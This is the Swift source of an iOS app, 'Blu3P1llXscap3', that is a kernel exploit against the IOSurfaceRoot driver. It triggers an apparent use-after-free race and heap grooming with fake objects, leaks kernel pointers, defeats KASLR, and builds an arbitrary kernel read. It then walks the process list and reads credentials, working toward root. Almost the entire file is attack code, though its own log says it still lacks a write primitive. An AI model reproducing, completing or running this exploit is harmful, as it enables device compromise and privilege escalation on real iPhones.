import SwiftUI
import UIKit
import Combine
import Foundation
import Darwin

// MARK: - Simple Log
final class Log: ObservableObject {
    static let shared = Log()
    @Published var lines: [String] = []
    func log(_ s: String) { 
        DispatchQueue.main.async { self.lines.append(s + "\n") }
        print(s); fflush(stdout)
        NSLog("%@", s)
    }
    func ok(_ s: String) { log("[+] \(s)") }
    func fail(_ s: String) { log("[-] \(s)") }
    func data(_ s: String) { log("[=] \(s)") }
}

// MARK: - IOKit
typealias io_t = UInt32
private let iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW)
private func sym<T>(_ n: String) -> T? { 
    guard let h = iokit, let p = dlsym(h, n) else { return nil } 
    return unsafeBitCast(p, to: T.self) 
}
private func mainPort() -> UInt32 { 
    // IOKit exports kIOMainPortDefault as a data symbol (= 0), not a function.
    // MACH_PORT_NULL lets IOServiceGetMatchingService use the default port.
    return 0
}
private func ioMatch(_ name: String) -> io_t {
    var buf = [CChar](repeating: 0, count: 128)
    for (i, b) in Array(name.utf8).enumerated() where i < 127 { buf[i] = CChar(b) }
    guard let f: @convention(c) (UInt32, CFMutableDictionary?) -> io_t = sym("IOServiceGetMatchingService"),
          let md: @convention(c) (UnsafePointer<CChar>) -> CFMutableDictionary? = sym("IOServiceMatching")
    else { return 0 }
    return f(mainPort(), md(&buf))
}
private func ioOpen(_ s: io_t) -> io_t? { 
    var c: io_t = 0 
    guard let f: @convention(c) (io_t, UInt32, UInt32, UnsafeMutablePointer<io_t>) -> Int32 = sym("IOServiceOpen") else { return nil } 
    return f(s, mach_task_self_, 0, &c) == 0 ? c : nil 
}
private func ioClose(_ c: io_t) { 
    guard let f: @convention(c) (io_t) -> Int32 = sym("IOServiceClose") else { return } 
    _ = f(c) 
}
private func makePort() -> UInt32 { 
    var p: UInt32 = 0
    mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &p)
    mach_port_insert_right(mach_task_self_, p, p, mach_msg_type_name_t(MACH_MSG_TYPE_MAKE_SEND))
    return p
}

private func sel17Async(_ c: io_t, key: UInt64, port: UInt32) -> UInt32 {
    var st = withUnsafeBytes(of: key) { Array($0) } + [UInt8](repeating: 0, count: 16)
    var i: [UInt64] = []
    var ref: UInt64 = 0
    guard let f: @convention(c) (io_t, UInt32, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32 = sym("IOConnectCallAsyncMethod") else { return 0xFFFFFFFF }
    return st.withUnsafeBytes { pin in
        UInt32(bitPattern: f(c, 17, port, &ref, 1, &i, 0, pin.baseAddress, st.count, nil, nil, nil, nil))
    }
}

// MARK: - Engine
final class Engine: ObservableObject {
    @Published var running = false
    @Published var hasKernelLeak = false
    @Published var hasKASLR = false
    @Published var hasArbitraryRead = false
    @Published var hasProcess = false
    @Published var hasRoot = false
    @Published var kernelPointers: [UInt64] = []
    @Published var kaslrSlide: UInt64 = 0
    @Published var kernelBase: UInt64 = 0
    @Published var ourProc: UInt64 = 0
    @Published var statusText = "Ready"
    
    private let RACE_KEY: UInt64 = 0xDEAD0001
    private let CANARY: UInt64 = 0x43414E415259
    private let UNSLID_BASE: UInt64 = 0xFFFFFE0007004000
    
    private let ALLPROC_OFFSET: UInt64 = 0xB914F00
    private let PROC_PID_OFFSET: UInt64 = 0x60
    private let PROC_CRED_OFFSET: UInt64 = 0x100
    private let PROC_NEXT_OFFSET: UInt64 = 0x0   // p_list.le_next (0x8 is le_prev)
    private let CRED_UID_OFFSET: UInt64 = 0x18
    private let CRED_GID_OFFSET: UInt64 = 0x1C
    
    private let vCandidates: [UInt64] = [
        0xfffffe003a354000, 0xfffffe0050098000,
        0xfffffe0037a28000, 0xfffffe0046628000,
        0xfffffe00491b8000, 0xfffffe00381ec000,
        0xfffffe00430fc000, 0xfffffe0047c5f000
    ]
    
    private let SEL0_XML: [UInt8] = { let s = "<dict><key>IOSurfaceWidth</key><integer>256</integer><key>IOSurfaceHeight</key><integer>256</integer><key>IOSurfaceBytesPerElement</key><integer>4</integer><key>IOSurfacePixelFormat</key><integer>1111970369</integer><key>IOSurfaceAllocSize</key><integer>262144</integer></dict>"; return Array(s.utf8) + [0] }()
    
    static func isKernelPointer(_ v: UInt64) -> Bool {
        let top = v >> 40
        return top == 0xFFFFFE || top == 0xFFFFFF
    }
    
    private var surfaceFlags: (scinN: Int, useStin: Bool, scoutN: Int)?
    private var winConn: io_t = 0
    private var winSID: UInt32 = 0
    private var localKernelPointers: [UInt64] = []
    
    func createSurface(_ c: io_t) -> UInt32 {
        if let f = surfaceFlags { return sel0Attempt(c, scinN: f.scinN, useStin: f.useStin, scoutN: f.scoutN).sid }
        for scinN in [1, 0] { for useStin in [true, false] { for scoutN in [0, 1] {
            let r = sel0Attempt(c, scinN: scinN, useStin: useStin, scoutN: scoutN)
            if r.kr == 0 && r.sid != 0 { surfaceFlags = (scinN, useStin, scoutN); return r.sid }
        } } }
        return 0
    }
    
    private func sel0Attempt(_ c: io_t, scinN: Int, useStin: Bool, scoutN: Int) -> (kr: UInt32, sid: UInt32) {
        var sc: [UInt64] = scinN == 1 ? [0] : [], outS: [UInt64] = scoutN == 1 ? [0] : []
        var buf = [UInt8](repeating: 0, count: 0xc68), bufSize = 0xc68
        guard let f: @convention(c) (io_t, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32 = sym("IOConnectCallMethod") else { return (0xFFFFFFFF, 0) }
        let kr = SEL0_XML.withUnsafeBytes { iptr -> Int32 in
            var inCnt = UInt32(sc.count), outCnt = UInt32(outS.count)
            return f(c, 0, &sc, inCnt, iptr.baseAddress, SEL0_XML.count, &outS, &outCnt, buf.withUnsafeMutableBytes { $0.baseAddress }, &bufSize)
        }
        let sid = buf.withUnsafeBytes { $0.load(fromByteOffset: 0x18, as: UInt32.self) }
        let sidOut = (scoutN == 1 && outS[0] != 0) ? UInt32(outS[0] & 0xFFFFFFFF) : 0
        return (UInt32(bitPattern: kr), sid != 0 ? sid : sidOut)
    }
    
    private func readbackFake(_ c: io_t, sid: UInt32) -> [UInt8] {
        var s: [UInt64] = [UInt64(sid), 0]
        var o: [UInt64] = [0, 0], oc = UInt32(2)
        var buf = [UInt8](repeating: 0, count: 1024), bs = 1024
        guard let f: @convention(c) (io_t, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32 = sym("IOConnectCallMethod") else { return [] }
        let kr = buf.withUnsafeMutableBytes { f(c, 51, &s, 2, nil, 0, &o, &oc, $0.baseAddress, &bs) }
        guard kr == 0 else { return [] }
        return buf
    }
    
    func kread(_ address: UInt64) -> UInt64? {
        guard winConn != 0, winSID != 0 else { return nil }
        
        var fake = [UInt8](repeating: 0, count: 48)
        withUnsafeBytes(of: self.CANARY) { bytes in for (i, b) in bytes.enumerated() where i < 8 { fake[0x08 + i] = b } }
        withUnsafeBytes(of: self.RACE_KEY) { bytes in for (i, b) in bytes.enumerated() where i < 8 { fake[0x10 + i] = b } }
        
        let fakeClientPtr = address &- 0xd8
        withUnsafeBytes(of: fakeClientPtr) { bytes in for (i, b) in bytes.enumerated() where i < 8 { fake[0x20 + i] = b } }
        
        var s: [UInt64] = [UInt64(winSID), 0]
        var o: [UInt64] = []
        var d = [UInt8](), ds = 0
        guard let f0: @convention(c) (io_t, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32 = sym("IOConnectCallMethod") else { return nil }
        
        let wkr = fake.withUnsafeBytes { UInt32(bitPattern: f0(winConn, 50, &s, 2, $0.baseAddress, fake.count, &o, nil, nil, nil)) }
        guard wkr == 0 else { return nil }
        
        var sel15In: [UInt64] = [UInt64(winSID), 0]
        var sel15Out: [UInt64] = []
        _ = f0(winConn, 15, &sel15In, 2, nil, 0, &sel15Out, nil, nil, nil)
        
        usleep(5000)
        
        let rb = readbackFake(winConn, sid: winSID)
        guard rb.count >= 0xe0 else { return nil }
        return rb.withUnsafeBytes { $0.load(fromByteOffset: 0xd8, as: UInt64.self) }
    }
    
    func findOurProcess(ourPID: UInt32) -> UInt64? {
        guard kernelBase != 0 else { return nil }
        
        guard let allproc = kread(kernelBase &+ ALLPROC_OFFSET) else { return nil }
        
        Log.shared.ok("allproc = 0x\(String(allproc, radix: 16))")
        
        var proc = allproc
        var count = 0
        
        while proc != 0 && count < 1000 {
            guard let pid = kread(proc &+ PROC_PID_OFFSET) else { break }
            
            if UInt32(pid & 0xFFFFFFFF) == ourPID {
                Log.shared.ok("★★★ FOUND OUR PROCESS at 0x\(String(proc, radix: 16)) (PID=\(pid)) ★★★")
                return proc
            }
            
            guard let next = kread(proc &+ PROC_NEXT_OFFSET) else { break }
            proc = next
            count += 1
            
            if count % 50 == 0 {
                Log.shared.log("  walked \(count) processes...")
            }
        }
        
        Log.shared.fail("Process not found after \(count) walks")
        return nil
    }
    
    func getRoot() -> Bool {
        guard ourProc != 0 else { return false }
        
        guard let cred = kread(ourProc &+ PROC_CRED_OFFSET) else {
            Log.shared.fail("Failed to read cred pointer")
            return false
        }
        
        Log.shared.ok("cred = 0x\(String(cred, radix: 16))")
        
        guard let uid = kread(cred &+ CRED_UID_OFFSET) else {
            Log.shared.fail("Failed to read uid")
            return false
        }
        
        Log.shared.log("current uid = \(uid)")
        
        if uid == 0 {
            Log.shared.ok("uid=0 confirmed")
            return true
        }
        Log.shared.fail("uid=\(uid): read-only, no write backend; cannot elevate")
        return false
    }
    
    func run() {
        Log.shared.log("[*] ENGINE.RUN() CALLED")
        
        guard !running else { 
            Log.shared.log("[!] Already running")
            return 
        }
        
        localKernelPointers = []
        winConn = 0
        winSID = 0
        
        DispatchQueue.main.async {
            self.running = true
            self.statusText = "Running..."
            self.kernelPointers = []
            self.hasKernelLeak = false
            self.hasKASLR = false
            self.hasArbitraryRead = false
            self.hasProcess = false
            self.hasRoot = false
            self.ourProc = 0
        }
        
        DispatchQueue.global().async {
            let log = Log.shared
            log.log("══ Blu3P1llXscap3 v13.1 LOG-FIX ══")
            
            let ourPID = getpid()
            log.log("[*] Our PID: \(ourPID)")
            
            // Phase 1
            log.log("[PHASE 1] Getting kernel leak...")
            
            let service = ioMatch("IOSurfaceRoot")
            guard service != 0, let conn = ioOpen(service) else {
                log.fail("Failed to open IOSurfaceRoot")
                DispatchQueue.main.async { self.statusText = "FAIL"; self.running = false }
                return
            }
            log.ok("IOSurfaceRoot: 0x\(String(conn, radix: 16))")
            
            guard let victim = ioOpen(service) else {
                log.fail("No victim")
                DispatchQueue.main.async { self.statusText = "FAIL"; self.running = false }
                return
            }
            
            let victimPort = makePort()
            _ = sel17Async(victim, key: self.RACE_KEY, port: victimPort)
            ioClose(victim)
            
            var staleHits = 0
            
            var echoHits = 0
            
            for i in 0..<512 {
                guard let g = ioOpen(service) else { continue }
                defer { if g != self.winConn { ioClose(g) } }
                
                let sid = self.createSurface(g)
                guard sid != 0 else { continue }
                
                let vIdx = i % self.vCandidates.count
                let vCandidate = self.vCandidates[vIdx]
                
                var fake = [UInt8](repeating: 0, count: 48)
                withUnsafeBytes(of: self.CANARY) { bytes in for (j, b) in bytes.enumerated() where j < 8 { fake[0x08 + j] = b } }
                withUnsafeBytes(of: self.RACE_KEY) { bytes in for (j, b) in bytes.enumerated() where j < 8 { fake[0x10 + j] = b } }
                withUnsafeBytes(of: vCandidate) { bytes in for (j, b) in bytes.enumerated() where j < 8 { fake[0x20 + j] = b } }
                
                var s: [UInt64] = [UInt64(sid), 0]
                var o: [UInt64] = []
                var d = [UInt8](), ds = 0
                guard let f0: @convention(c) (io_t, UInt32, UnsafePointer<UInt64>?, UInt32, UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32 = sym("IOConnectCallMethod") else { continue }
                
                let wkr = fake.withUnsafeBytes { UInt32(bitPattern: f0(g, 50, &s, 2, $0.baseAddress, fake.count, &o, nil, nil, nil)) }
                guard wkr == 0 else { continue }
                
                let port = makePort()
                let kr = sel17Async(g, key: self.RACE_KEY, port: port)
                
                if kr == 0 {
                    staleHits += 1
                    log.log("[=] sel17 async accepted (#\(staleHits)) at groom #\(i)")
                    
                    let rb = self.readbackFake(g, sid: sid)
                    for j in stride(from: 0, to: rb.count - 8, by: 8) {
                        let v = rb.withUnsafeBytes { $0.load(fromByteOffset: j, as: UInt64.self) }
                        if self.vCandidates.contains(v) {
                            if j == 0x20 {
                                echoHits += 1
                                log.log("[=] ECHO: rb[0x20] = our own input 0x\(String(v, radix: 16)) — not kernel memory")
                                continue
                            }
                            if !Self.isKernelPointer(v) {
                                log.log("[=] ignored non-kernel 0x\(String(v, radix: 16)) at rb+0x\(String(j, radix: 16))")
                                continue
                            }
                            log.ok("★★★ KERNEL LEAK: 0x\(String(v, radix:16)) ★★★")
                            self.localKernelPointers.append(v)
                            
                            DispatchQueue.main.async {
                                self.kernelPointers.append(v)
                                self.hasKernelLeak = true
                            }
                            
                            if self.winConn == 0 {
                                self.winConn = g
                                self.winSID = sid
                            }
                        }
                    }
                    
                    if staleHits >= 3 { break }
                }
            }
            
            // Phase 2
            log.log("[PHASE 2] Calculating KASLR...")
            
            if let first = self.localKernelPointers.first, Self.isKernelPointer(first) {
                let slide = (first &- self.UNSLID_BASE) & ~UInt64(0x3FFF)
                let kbase = self.UNSLID_BASE &+ slide
                guard slide < 0x4000_0000 else {
                    log.fail("Implausible KASLR slide 0x\(String(slide, radix: 16)) — refusing to continue")
                    DispatchQueue.main.async { self.statusText = "BAD LEAK"; self.running = false }
                    return
                }
                
                DispatchQueue.main.async {
                    self.kaslrSlide = slide
                    self.kernelBase = kbase
                    self.hasKASLR = true
                }
                
                log.ok("★ KASLR slide = 0x\(String(slide, radix: 16))")
                log.ok("★ Kernel base = 0x\(String(kbase, radix: 16))")
                
                // Phase 3
                log.log("[PHASE 3] Testing arbitrary read...")
                
                if self.winConn != 0 {
                    if let val = self.kread(kbase), val != 0, Self.isKernelPointer(val) {
                        log.ok("★★★ ARBITRARY READ WORKS! Value: 0x\(String(val, radix: 16)) ★★★")
                        DispatchQueue.main.async {
                            self.hasArbitraryRead = true
                        }
                        
                        // Phase 4
                        log.log("[PHASE 4] Finding our process...")
                        
                        if let proc = self.findOurProcess(ourPID: UInt32(ourPID)) {
                            DispatchQueue.main.async {
                                self.ourProc = proc
                                self.hasProcess = true
                            }
                            
                            // Phase 5
                            log.log("[PHASE 5] Getting ROOT...")
                            
                            if self.getRoot() {
                                DispatchQueue.main.async {
                                    self.hasRoot = true
                                    self.statusText = "★★★ ROOT ACHIEVED! ★★★"
                                }
                                log.ok("★★★★★ ROOT! ★★★★★")
                            }
                        }
                    } else {
                        log.fail("Arbitrary read failed")
                    }
                }
            } else {
                log.fail("No kernel pointers!")
            }
            
            DispatchQueue.main.async {
                if ProcessInfo.processInfo.arguments.contains("-autorun") {
                    DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) { exit(0) }
                }
                if !self.hasRoot {
                    if self.hasProcess {
                        self.statusText = "Process found, need write"
                    } else if self.hasArbitraryRead {
                        self.statusText = "Arbitrary read OK"
                    } else if self.hasKASLR {
                        self.statusText = "KASLR OK"
                    } else if echoHits > 0 {
                        self.statusText = "ECHO ONLY — NOT A PRIMITIVE"
                    } else {
                        self.statusText = "Leak only"
                    }
                }
                Log.shared.log("[VERDICT] \(self.statusText)")
                self.running = false
            }
        }
    }
}

// MARK: - App
@main
struct Blu3P1llXscap3App: App {
    init() { Log.shared.log("Blu3P1llXscap3 v13.1 LOG-FIX") }
    var body: some Scene { WindowGroup { ContentView() } }
}

struct ContentView: View {
    @StateObject private var engine = Engine()
    @StateObject private var log = Log.shared
    
    var body: some View {
        VStack(spacing: 0) {
            VStack(spacing: 4) {
                Text("Blu3P1llXscap3")
                    .font(.system(size: 28, weight: .bold, design: .monospaced))
                    .foregroundColor(.green)
                Text("v13.1 LOG-FIX")
                    .font(.system(size: 12, design: .monospaced))
                    .foregroundColor(.gray)
                Text(engine.statusText)
                    .font(.system(size: 14, weight: .bold, design: .monospaced))
                    .foregroundColor(engine.hasRoot ? .yellow : engine.hasArbitraryRead ? .green : engine.running ? .orange : .white)
                
                if engine.hasKASLR {
                    Text("KASLR: 0x\(String(engine.kaslrSlide, radix: 16))")
                        .font(.system(size: 10, design: .monospaced))
                        .foregroundColor(.cyan)
                }
                if engine.hasProcess {
                    Text("Proc: 0x\(String(engine.ourProc, radix: 16))")
                        .font(.system(size: 10, design: .monospaced))
                        .foregroundColor(.yellow)
                }
            }
            .padding()
            
            ScrollViewReader { proxy in
                ScrollView {
                    LazyVStack(alignment: .leading, spacing: 2) {
                        ForEach(Array(log.lines.enumerated()), id: \.offset) { idx, line in
                            Text(line)
                                .font(.system(size: 11, design: .monospaced))
                                .foregroundColor(lineColor(line))
                                .id(idx)
                        }
                    }
                    .padding()
                }
                .background(Color.black)
                .onChange(of: log.lines.count) { _ in
                    if let last = log.lines.indices.last {
                        proxy.scrollTo(last, anchor: .bottom)
                    }
                }
            }
            
            Button(action: {
                print("=== BUTTON TAPPED ===")
                engine.run()
            }) {
                HStack {
                    Image(systemName: engine.running ? "bolt.fill" : "play.fill")
                    Text(engine.running ? "Running..." : "Run LOG-FIX")
                }
                .font(.system(size: 16, weight: .bold, design: .monospaced))
                .frame(maxWidth: .infinity)
                .padding()
                .background(engine.running ? Color.orange : Color.green)
                .foregroundColor(.black)
                .cornerRadius(12)
            }
            .disabled(engine.running)
            .padding()
        }
        .background(Color(white: 0.05))
        .preferredColorScheme(.dark)
        .onAppear {
            // Test harness only: launch with -autorun to start without a tap.
            if ProcessInfo.processInfo.arguments.contains("-autorun") {
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.5) { engine.run() }
            }
        }
    }
    
    private func lineColor(_ line: String) -> Color {
        if line.contains("★★★") { return .yellow }
        if line.contains("★") { return .yellow }
        if line.contains("[+]") { return .green }
        if line.contains("[-]") { return .red }
        if line.contains("[=]") { return .cyan }
        return Color(white: 0.8)
    }
}
